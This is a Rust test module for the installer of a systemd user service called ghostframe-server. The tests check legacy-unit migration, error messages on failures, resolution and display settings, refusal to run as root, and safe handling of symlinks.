        let (unit, out) = install_max(&sb, Some(MaxResolution::Limit(1280, 720)));
        assert!(
            unit.contains("GHOSTFRAME_MAX_RESOLUTION=1280x720"),
            "{unit}"
        );
        assert!(out.contains("from --max-resolution"), "{out}");
    }

    #[test]
    fn an_unreadable_installed_unit_falls_back_to_the_default_and_says_so() {
        let sb = Sandbox::new();
        let unit_path = sb.paths.unit_dir.join(UNIT_NAME);
        for junk in [
            "not a unit at all\n".to_string(),
            // Our shape, but a value this installer never writes.
            "[Service]\nEnvironment=GHOSTFRAME_MAX_RESOLUTION=huge\nExecStart=x\n".to_string(),
            // A quoted form this installer never writes: unreadable, not "none".
            "[Service]\nEnvironment=\"GHOSTFRAME_MAX_RESOLUTION=2560x1440\"\nExecStart=x\n"
                .to_string(),
            // Two settings: which one wins is not ours to guess.
            "[Service]\nEnvironment=GHOSTFRAME_MAX_RESOLUTION=1x1\n\
             Environment=GHOSTFRAME_MAX_RESOLUTION=2x2\nExecStart=x\n"
                .to_string(),
        ] {
            sb.touch(&unit_path);
            std::fs::write(&unit_path, junk).unwrap();
            let (unit, out) = install_max(&sb, None);
            assert!(
                unit.contains("GHOSTFRAME_MAX_RESOLUTION=1920x1080"),
                "{unit}"
            );
            assert!(out.contains("could not read the cap back"), "{out}");
        }
    }

    #[test]
    fn no_user_manager_fails_before_anything_is_touched() {
        let sb = Sandbox::new();
        let legacy = legacy_layout(&sb);
        let rec = Recorder {
            fail_on: vec!["show-environment".into()],
            ..Recorder::default()
        };
        let (r, sys, _) = sb.run_install_with(false, false, rec);
        let e = r.unwrap_err();
        assert!(e.contains("from your desktop session"), "{e}");
        assert_eq!(sys.calls, ["show-environment"]);
        assert!(!sb.paths.bin.exists() && !sb.paths.unit_dir.join(UNIT_NAME).exists());
        for p in &legacy {
            assert!(p.exists());
        }
    }

    #[test]
    fn a_failed_stop_is_fatal_before_any_delete_or_adopt_and_a_rerun_retries() {
        let sb = Sandbox::new();
        let legacy = legacy_layout(&sb);
        write_state(&sb.state, true);
        let rec = Recorder {
            fail_on: vec!["stop ghostframe-xdaemon.service".into()],
            ..Recorder::default()
        };
        let (r, sys, _) = sb.run_install_with(false, false, rec);
        let e = r.unwrap_err();
        assert!(e.contains("re-run"), "{e}");
        for p in &legacy {
            assert!(
                p.exists(),
                "{} deleted despite the failed stop",
                p.display()
            );
        }
        assert!(
            !state::state_dir_seeded(&sb.state),
            "adopted despite failed stop"
        );
        assert!(!sys.calls.iter().any(|c| c.starts_with("restart")));
        // The files are still there, so the re-run stops again and finishes.
        let (r, sys, _) = sb.run_install(false, false);
        r.unwrap();
        assert!(
            sys.calls
                .contains(&"stop ghostframe-xdaemon.service".to_string())
        );
        assert!(state::state_dir_seeded(&sb.state));
    }

    #[test]
    fn units_are_stopped_by_name_even_when_their_files_are_gone() {
        let sb = Sandbox::new();
        let (r, sys, _) = sb.run_install(false, false);
        r.unwrap();
        assert!(
            sys.calls
                .contains(&"stop ghostframe-xdaemon.service".to_string())
        );
    }

    #[test]
    fn a_failing_systemctl_after_the_files_says_rerun_is_safe() {
        let sb = Sandbox::new();
        let rec = Recorder {
            fail_on: vec!["restart ghostframe-server.service".into()],
            ..Recorder::default()
        };
        let e = sb.run_install_with(true, false, rec).0.unwrap_err();
        assert!(e.contains("re-running"), "{e}");
        assert!(e.contains("systemctl --user daemon-reload && systemctl --user enable --now ghostframe-server.service"), "{e}");
    }

    #[test]
    fn an_active_headless_session_is_warned_about() {
        let sb = Sandbox::new();
        sb.touch(&sb.paths.unit_dir.join("ghostframe-xorg.service"));
        let rec = Recorder {
            active: vec!["ghostframe-xorg.service".into()],
            ..Recorder::default()
        };
        let (r, _, out) = sb.run_install_with(false, false, rec);
        r.unwrap();
        assert!(out.contains("ends that graphical session"), "{out}");
        let (_, _, out) = sb.run_install(false, false);
        assert!(!out.contains("ends that graphical session"), "{out}");
    }

    #[test]
    fn uninstall_continues_past_a_failed_disable_and_removes_the_wants_link() {
        let sb = Sandbox::new();
        sb.run_install(false, false).0.unwrap();
        let link = sb
            .paths
            .unit_dir
            .join("graphical-session.target.wants")
            .join(UNIT_NAME);
        sb.touch(&link);
        let mut sys = Recorder {
            fail_on: vec!["disable --now ghostframe-server.service".into()],
            ..Recorder::default()
        };
        let mut out = Vec::new();
        uninstall(&sb.paths, &mut sys, &mut out).unwrap();
        let out = String::from_utf8(out).unwrap();
        assert!(out.contains("injected"), "{out}");
        assert!(!link.exists() && !sb.paths.bin.exists());
        assert!(!sb.paths.unit_dir.join(UNIT_NAME).exists());
        assert!(sys.calls.contains(&"daemon-reload".to_string()));
    }

    #[test]
    fn dropin_files_are_listed_and_foreign_ones_get_a_hint() {
        let sb = Sandbox::new();
        let d = sb.paths.unit_dir.join("ghostframe-xdaemon.service.d");
        sb.touch(&d.join("50-force-root-get-image.conf"));
        let (_, _, out) = sb.run_install(false, false);
        assert!(
            out.contains(
                "removing drop-in ghostframe-xdaemon.service.d/50-force-root-get-image.conf"
            ),
            "{out}"
        );
        assert!(!out.contains("systemctl --user edit"), "{out}");
        sb.touch(&d.join("local.conf"));
        let (_, _, out) = sb.run_install(false, false);
        assert!(
            out.contains("systemctl --user edit ghostframe-server"),
            "{out}"
        );
        assert!(out.contains("GHOSTFRAME_ATTACH_MAX_RESOLUTION"), "{out}");
    }

    #[test]
    fn a_directory_named_like_a_legacy_unit_is_refused_not_deleted() {
        let sb = Sandbox::new();
        let dir = sb.paths.unit_dir.join("ghostframe-wm.service");
        sb.touch(&dir.join("precious"));
        let e = sb.run_install(false, false).0.unwrap_err();
        assert!(e.contains("refusing to remove"), "{e}");
        assert!(dir.join("precious").exists());
    }

    #[test]
    fn a_symlinked_wants_dir_is_not_followed() {
        let sb = Sandbox::new();
        let outside = sb.root.path().join("outside.wants");
        sb.touch(&outside.join("ghostframe-xdaemon.service"));
        std::fs::create_dir_all(&sb.paths.unit_dir).unwrap();
        std::os::unix::fs::symlink(&outside, sb.paths.unit_dir.join("evil.wants")).unwrap();
        sb.run_install(false, false).0.unwrap();
        assert!(outside.join("ghostframe-xdaemon.service").exists());
    }

    #[test]
    fn a_stale_staging_file_is_not_written_through() {
        let sb = Sandbox::new();
        let victim = sb.root.path().join("victim");
        std::fs::write(&victim, b"keep").unwrap();
        std::fs::create_dir_all(sb.paths.bin.parent().unwrap()).unwrap();
        std::os::unix::fs::symlink(&victim, sb.paths.bin.with_extension("new")).unwrap();
        sb.run_install(false, false).0.unwrap();
        assert_eq!(std::fs::read(&victim).unwrap(), b"keep");
        assert_eq!(std::fs::read(&sb.paths.bin).unwrap(), b"binary v2");
        assert!(!sb.paths.bin.with_extension("new").exists());
    }

    #[test]
    fn home_must_be_absolute_and_the_passwd_home() {
        assert_eq!(
            validated_home(Some("/srv/alice"), Some("/srv/alice")).unwrap(),
            PathBuf::from("/srv/alice")
        );
        let e = validated_home(Some("srv/alice"), Some("/srv/alice")).unwrap_err();
        assert!(e.contains("not an absolute path"), "{e}");
        let e = validated_home(Some("/tmp/fake"), Some("/srv/alice")).unwrap_err();
        assert!(e.contains("not your passwd home /srv/alice"), "{e}");
        assert!(validated_home(None, Some("/srv/alice")).is_err());
        assert!(validated_home(Some("/srv/alice"), None).is_err());
    }

    #[test]
    fn the_cgroup_parse_finds_the_headless_session_in_v2_and_v1() {
        let v2 =
            "0::/user.slice/user-1000.slice/user@1000.service/app.slice/ghostframe-wm.service\n";
        assert!(in_legacy_headless_cgroup(v2));
        let xorg = "0::/user.slice/user@1000.service/ghostframe-xorg-vt7.service\n";
        assert!(in_legacy_headless_cgroup(xorg));
        let hybrid = "12:cpu:/user.slice\n1:name=systemd:/user.slice/user@1000.service/ghostframe-wm.service\n0::/user.slice\n";
        assert!(in_legacy_headless_cgroup(hybrid));
        // Not the headless session: a desktop terminal, ssh, the new service,
        // and look-alike names.
        for no in [
            "0::/user.slice/user-1000.slice/session-3.scope\n",
            "0::/user.slice/user@1000.service/app.slice/ghostframe-server.service\n",
            "0::/user.slice/user@1000.service/ghostframe-install.service\n",
            "0::/user.slice/my-ghostframe-wm.service\n",
            "0::/user.slice/ghostframe-xorg.timer\n",
            "",
        ] {
            assert!(!in_legacy_headless_cgroup(no), "{no:?}");
        }
    }

    #[test]
    fn inside_the_headless_session_install_reexecs_as_a_transient_unit_once() {
        let cg = "0::/user.slice/user@1000.service/ghostframe-wm.service\n";
        let exe = Path::new("/proc/self/exe");
        let args = install_args(true, Some(MaxResolution::Limit(1920, 1080)), None);
        let mut sys = Recorder::default();
        let mut out = Vec::new();
        let done = maybe_detach(&mut sys, cg, false, exe, &args, &mut out).unwrap();
        assert!(done);
        assert_eq!(sys.runs.len(), 1);
        let run = &sys.runs[0];
        assert_eq!(
            run[..3],
            ["--user", "--collect", "--unit=ghostframe-install"]
        );
        assert!(run.contains(&"--setenv=GHOSTFRAME_INSTALL_DETACHED=1".to_string()));
        assert!(!run.iter().any(|a| a.contains("XDG_STATE_HOME")));
        assert_eq!(
            run[run.len() - 5..],
            [
                "/proc/self/exe",
                "install",
                "--force",
                "--max-resolution",
                "1920x1080"
            ]
        );
        let out = String::from_utf8(out).unwrap();
        assert!(
            out.contains("journalctl --user -u ghostframe-install -f"),
            "{out}"
        );
        // The re-exec'd copy, and a session that is not the headless one, run in place.
        let mut sys = Recorder::default();
        assert!(!maybe_detach(&mut sys, cg, true, exe, &args, &mut Vec::new()).unwrap());
        assert!(
            !maybe_detach(
                &mut sys,
                "0::/user.slice/session-1.scope\n",
                false,
                exe,
                &args,
                &mut Vec::new()
            )
            .unwrap()
        );
        assert!(sys.runs.is_empty());
        assert_eq!(
            install_args(false, Some(MaxResolution::Unlimited), None),
            ["install", "--max-resolution", "none"]
        );
        // Absent stays absent, so the re-exec'd copy resolves it itself.
        assert_eq!(install_args(true, None, None), ["install", "--force"]);
        assert!(
            out.contains("handed off, not that it has finished"),
            "{out}"
        );
    }

    #[test]
    fn install_args_round_trip_through_the_clap_parser() {
        use clap::Parser;
        for force in [false, true] {
            for max in [
                None,
                Some(MaxResolution::Unlimited),
                Some(MaxResolution::Limit(1920, 1080)),
                Some(MaxResolution::Limit(3840, 2160)),
            ] {
                for display in [None, Some(":0"), Some(":12.1")] {
                    let argv = std::iter::once("ghostframe-server".to_string())
                        .chain(install_args(force, max, display));
                    let cli = crate::cli::Cli::try_parse_from(argv).unwrap();
                    assert_eq!(
                        cli.command,
                        crate::cli::Command::Install {
                            force,
                            max_resolution: max,
                            display: display.map(String::from)
                        }
                    );
                }
            }
        }
    }

    #[test]
    fn a_failing_systemd_run_says_nothing_was_changed_or_that_one_is_running() {
        let cg = "0::/user.slice/ghostframe-wm.service\n";
        let run = |err: &str| {
            let mut sys = Recorder {
                run_err: Some(err.into()),
                ..Recorder::default()
            };
            maybe_detach(&mut sys, cg, false, Path::new("/x"), &[], &mut Vec::new()).unwrap_err()
        };
        let e = run("systemd-run failed: Failed to connect to bus");
        assert!(
            e.contains("no unit was written and nothing was stopped"),
            "{e}"
        );
        let e = run("systemd-run failed: Unit ghostframe-install.service already exists.");
        assert!(
            e.contains("an install is already running: journalctl --user -u ghostframe-install -f"),
            "{e}"
        );
    }

    #[test]
    fn the_last_ts_state_dir_wins_and_escapes_inside_quotes_work() {
        let p = ts_state_dir_from_environment;
        // A drop-in's assignment comes later in the list and overrides.
        assert_eq!(
            p("TS_STATE_DIR=/first A=1 TS_STATE_DIR=/second"),
            Some(PathBuf::from("/second"))
        );
        // The last one counts even when it is unusable.
        assert_eq!(p("TS_STATE_DIR=/first TS_STATE_DIR=rel"), None);
        assert_eq!(
            p(r#""TS_STATE_DIR=/a\"b c" X=1"#),
            Some(PathBuf::from("/a\"b c"))
        );
        assert_eq!(p(r#""TS_STATE_DIR=/a\\b""#), Some(PathBuf::from("/a\\b")));
    }

    #[test]
    fn the_wayland_warning_reads_the_manager_and_the_shell() {
        assert!(wayland_warning("DISPLAY=:0\n", None).is_none());
        // An empty value is not a Wayland session.
        assert!(wayland_warning("WAYLAND_DISPLAY=\n", None).is_none());
        let w = wayland_warning("DISPLAY=:0\nWAYLAND_DISPLAY=wayland-1\n", None).unwrap();
        assert!(
            w.contains("wayland-1") && w.contains("the user manager"),
            "{w}"
        );
        assert!(w.contains("unset-environment"));
        let w = wayland_warning("DISPLAY=:0\n", Some("wayland-0")).unwrap();
        assert!(w.contains("wayland-0") && w.contains("this shell"), "{w}");
    }

    #[test]
    fn install_warns_about_wayland_from_either_source() {
        let sb = Sandbox::new();
        let sysroot = sb.sysroot();
        let run = |manager_env: Option<&str>, shell: Option<&str>| {
            let mut ctx = sb.ctx(&sysroot, false);
            ctx.shell_wayland = shell;
            let mut sys = Recorder {
                manager_env: manager_env.map(Into::into),
                unit_path: Some(sb.paths.unit_dir.join(UNIT_NAME)),
                ..Recorder::default()
            };
            let mut out = Vec::new();
            install(&ctx, true, None, None, &mut sys, &mut out).unwrap();
            String::from_utf8(out).unwrap()
        };
        assert!(!run(None, None).contains("WAYLAND_DISPLAY"));
        let out = run(Some("WAYLAND_DISPLAY=wayland-0\n"), None);
        assert!(out.contains("set in the user manager"), "{out}");
        let out = run(None, Some("wayland-0"));
        assert!(out.contains("set in this shell"), "{out}");
    }

    #[test]
    fn the_state_dir_warning_names_only_what_it_compared() {
        let a = Path::new("/h/.local/state/ghostframe");
        assert!(state_dir_mismatch_warning(a, a, true).is_none());
        let w = state_dir_mismatch_warning(Path::new("/elsewhere"), a, true).unwrap();
        assert!(
            w.contains("/elsewhere")
                && w.contains("the installed service reads")
                && w.contains("XDG_STATE_HOME"),
            "{w}"
        );
        let w = state_dir_mismatch_warning(Path::new("/elsewhere"), a, false).unwrap();
        assert!(
            w.contains("TS_STATE_DIR") && !w.contains("XDG_STATE_HOME"),
            "{w}"
        );
    }

    #[test]
    fn the_manager_reports_the_state_dir_the_unit_uses() {
        let mut sys = Recorder {
            env_line: Some("DISPLAY=:0 TS_STATE_DIR=/srv/x/ghostframe".into()),
            ..Recorder::default()
        };
        assert_eq!(
            manager_unit_state_dir(&mut sys),
            Some(PathBuf::from("/srv/x/ghostframe"))
        );
        assert_eq!(manager_unit_state_dir(&mut Recorder::default()), None);
    }

    #[test]
    fn the_detached_copy_is_told_the_cap_the_terminal_printed() {
        let sb = Sandbox::new();
        let unit = sb.paths.unit_dir.join(UNIT_NAME);
        sb.touch(&unit);
        std::fs::write(&unit, render_unit(MaxResolution::Limit(2560, 1440), ":0")).unwrap();
        let (args, line) = detach_install_args(true, None, None, &unit);
        assert_eq!(
            args,
            [
                "install",
                "--force",
                "--max-resolution",
                "2560x1440",
                "--display",
                ":0"
            ]
        );
        assert!(line.contains("max resolution: 2560x1440 (kept"), "{line}");
        assert!(
            line.contains("display: :0 (kept from the installed"),
            "{line}"
        );
        // An explicit flag wins; `none` is passed on as such.
        let (args, line) = detach_install_args(false, Some(MaxResolution::Unlimited), None, &unit);
        assert_eq!(
            args,
            ["install", "--max-resolution", "none", "--display", ":0"]
        );
        assert!(
            line.contains("max resolution: none (from --max-resolution)"),
            "{line}"
        );
        // First install: the default, explicitly.
        let (args, _) = detach_install_args(false, None, None, &sb.paths.unit_dir.join("absent"));
        assert_eq!(
            args,
            [
                "install",
                "--max-resolution",
                "1920x1080",
                "--display",
                ":0"
            ]
        );
    }

    #[test]
    fn detached_install_passes_the_display_explicitly() {
        // The transient unit's environment is the manager's, not this shell's:
        // whatever the terminal resolved must travel as an argument.
        let sb = Sandbox::new();
        let unit = sb.paths.unit_dir.join(UNIT_NAME);
        let absent = sb.paths.unit_dir.join("absent");
        // The flag, as given.
        let (args, line) = detach_install_args(false, None, Some(":2"), &absent);
        assert_eq!(args[args.len() - 2..], ["--display", ":2"], "{args:?}");
        assert!(line.contains("from --display"), "{line}");
        // Else what is installed.
        sb.touch(&unit);
        std::fs::write(&unit, render_unit(MaxResolution::Unlimited, ":3")).unwrap();
        let (args, line) = detach_install_args(false, None, None, &unit);
        assert_eq!(args[args.len() - 2..], ["--display", ":3"], "{args:?}");
        assert!(line.contains("kept from the installed"), "{line}");
        // Nothing to go on: `:0`, passed on explicitly and warned about.
        let (args, line) = detach_install_args(false, None, None, &absent);
        assert_eq!(args[args.len() - 2..], ["--display", ":0"], "{args:?}");
        assert!(line.contains("warning:"), "{line}");
    }

    #[test]
    fn root_is_refused_before_anything() {
        assert!(
            refuse_root(0, "install")
                .unwrap_err()
                .contains("refusing to install as root")
        );
        for cmd in ["login", "logout", "uninstall"] {
            let e = refuse_root(0, cmd).unwrap_err();
            assert!(
                e.contains(&format!("refusing to {cmd} as root"))
                    && e.contains(&format!("`ghostframe-server {cmd}`")),
                "{e}"
            );
        }
        assert!(refuse_root(1000, "login").is_ok());
    }

    #[test]
    fn only_exit_5_of_stop_is_forgiven() {
        assert!(stop_ok(&["stop", "x.service"], Some(5)));
        assert!(!stop_ok(&["stop", "x.service"], Some(1)));
        assert!(!stop_ok(&["stop", "x.service"], None));
        assert!(!stop_ok(&["enable", "x.service"], Some(5)));
    }

    #[test]
    fn ts_state_dir_is_read_from_the_manager_environment() {
        let p = |s: &str| ts_state_dir_from_environment(s);
        assert_eq!(
            p(
                "DISPLAY=:0 TS_STATE_DIR=/srv/a/.local/state/ghostframe GHOSTFRAME_MAX_RESOLUTION=1920x1080"
            ),
            Some(PathBuf::from("/srv/a/.local/state/ghostframe"))
        );
        assert_eq!(
            p("DISPLAY=:0 \"TS_STATE_DIR=/srv/a b/state\" X=1"),
            Some(PathBuf::from("/srv/a b/state"))
        );
        assert_eq!(p("DISPLAY=:0"), None);
        assert_eq!(p("TS_STATE_DIR=relative"), None);
        assert_eq!(p(""), None);
    }

    #[test]
    fn adoption_uses_the_state_dir_the_manager_reports() {
        let sb = Sandbox::new();
        let other = sb.root.path().join("elsewhere/ghostframe");
        let rec = Recorder {
            env_line: Some(format!("DISPLAY=:0 TS_STATE_DIR={}", other.display())),
            write_state_on: Some(("stop ghostframe-xdaemon.service".into(), other.clone())),
            ..Recorder::default()
        };
        let (r, sys, out) = sb.run_install_with(false, false, rec);
        r.unwrap();
        assert!(state::state_dir_seeded(&other), "{out}");
        assert!(!state::state_dir_seeded(&sb.state));
        assert!(
            sys.calls
                .contains(&"restart ghostframe-server.service".to_string())
        );
        assert!(!out.contains("could not read TS_STATE_DIR"), "{out}");
    }

    #[test]
    fn an_unreadable_manager_environment_falls_back_with_a_warning() {
        let sb = Sandbox::new();
        let (r, _, out) = sb.run_install(false, false);
        r.unwrap();
        assert!(
            out.contains("could not read TS_STATE_DIR from the user manager"),
            "{out}"
        );
    }

    #[test]
    fn a_symlinked_home_matches_its_target_and_the_passwd_spelling_is_returned() {
        let root = tempfile::tempdir().unwrap();
        let real = root.path().join("real");
        std::fs::create_dir(&real).unwrap();
        let link = root.path().join("link");
        std::os::unix::fs::symlink(&real, &link).unwrap();
        let (real_s, link_s) = (real.to_str().unwrap(), link.to_str().unwrap());
        assert_eq!(validated_home(Some(link_s), Some(real_s)).unwrap(), real);
        assert_eq!(validated_home(Some(real_s), Some(link_s)).unwrap(), link);
        let other = root.path().join("other");
        std::fs::create_dir(&other).unwrap();
        assert!(validated_home(Some(other.to_str().unwrap()), Some(real_s)).is_err());
        // Trailing slash, unresolvable paths compared literally.
        assert!(validated_home(Some("/srv/alice/"), Some("/srv/alice")).is_ok());
        assert!(validated_home(Some("/srv/alice"), Some("/srv/alice/")).is_ok());
    }

    #[test]
    fn the_empty_target_wants_dir_goes_but_a_foreign_one_stays() {
        let sb = Sandbox::new();
        let units = &sb.paths.unit_dir;
        sb.touch(&units.join("ghostframe.target.wants/ghostframe-xdaemon.service"));
        sb.touch(&units.join("ghostframe-wm.service.wants/mine.service"));
        sb.run_install(false, false).0.unwrap();
        assert!(!units.join("ghostframe.target.wants").exists());
        assert!(
            units
                .join("ghostframe-wm.service.wants/mine.service")
                .exists()
        );
    }

    #[test]
    fn a_failure_before_the_old_units_are_stopped_says_to_rerun_not_enable_now() {
        let sb = Sandbox::new();
        let rec = Recorder {
            fail_on: vec!["enable ghostframe-server.service".into()],
            ..Recorder::default()
        };
        let e = sb.run_install_with(false, false, rec).0.unwrap_err();
        assert!(
            e.contains("re-running `ghostframe-server install` is safe"),
            "{e}"
        );
        assert!(!e.contains("enable --now"), "{e}");
    }

    #[test]
    fn login_and_capture_refuse_while_the_old_xdaemon_is_around() {
        let sb = Sandbox::new();
        let home = sb.root.path().join("home");
        assert!(refuse_if_legacy_xdaemon(Some(&home), || false).is_ok());
        assert!(refuse_if_legacy_xdaemon(None, || false).is_ok());
        let e = refuse_if_legacy_xdaemon(Some(&home), || true).unwrap_err();
        assert!(e.contains("installed or running"), "{e}");
        assert!(
            e.contains("systemctl --user stop ghostframe-xdaemon.service"),
            "{e}"
        );
        sb.touch(&sb.paths.unit_dir.join("ghostframe-xdaemon.service"));
        let e =
            refuse_if_legacy_xdaemon(Some(&home), || panic!("file check comes first")).unwrap_err();
        assert!(e.contains("run `ghostframe-server install` first"), "{e}");
    }
}
